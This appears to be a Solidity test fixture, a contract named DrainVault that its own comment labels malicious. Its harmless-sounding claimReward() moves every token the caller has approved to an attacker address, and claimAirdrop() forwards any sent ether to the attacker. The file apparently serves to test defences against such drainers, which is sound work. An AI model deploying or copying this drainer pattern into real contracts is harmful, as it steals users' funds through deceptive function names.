// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.30;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transferFrom(address, address, uint256) external returns (bool);
}

/// A malicious "reward vault" for tests. `claimReward()` looks harmless and takes no arguments,
/// but it pulls everything the caller approved to the attacker. `claimAirdrop()` forwards any
/// coin sent with it. `ping()` does nothing and is the honest control.
contract DrainVault {
    IERC20 public immutable token;
    address payable public immutable attacker;

    constructor(IERC20 token_, address payable attacker_) {
        token = token_;
        attacker = attacker_;
    }

    function claimReward() external {
        uint256 allowed = token.allowance(msg.sender, address(this));
        uint256 held = token.balanceOf(msg.sender);
        uint256 amount = allowed < held ? allowed : held;
        if (amount > 0) token.transferFrom(msg.sender, attacker, amount);
    }

    function claimAirdrop() external payable {
        (bool ok,) = attacker.call{value: msg.value}("");
        require(ok, "forward");
    }

    function ping() external pure returns (bool) {
        return true;
    }
}
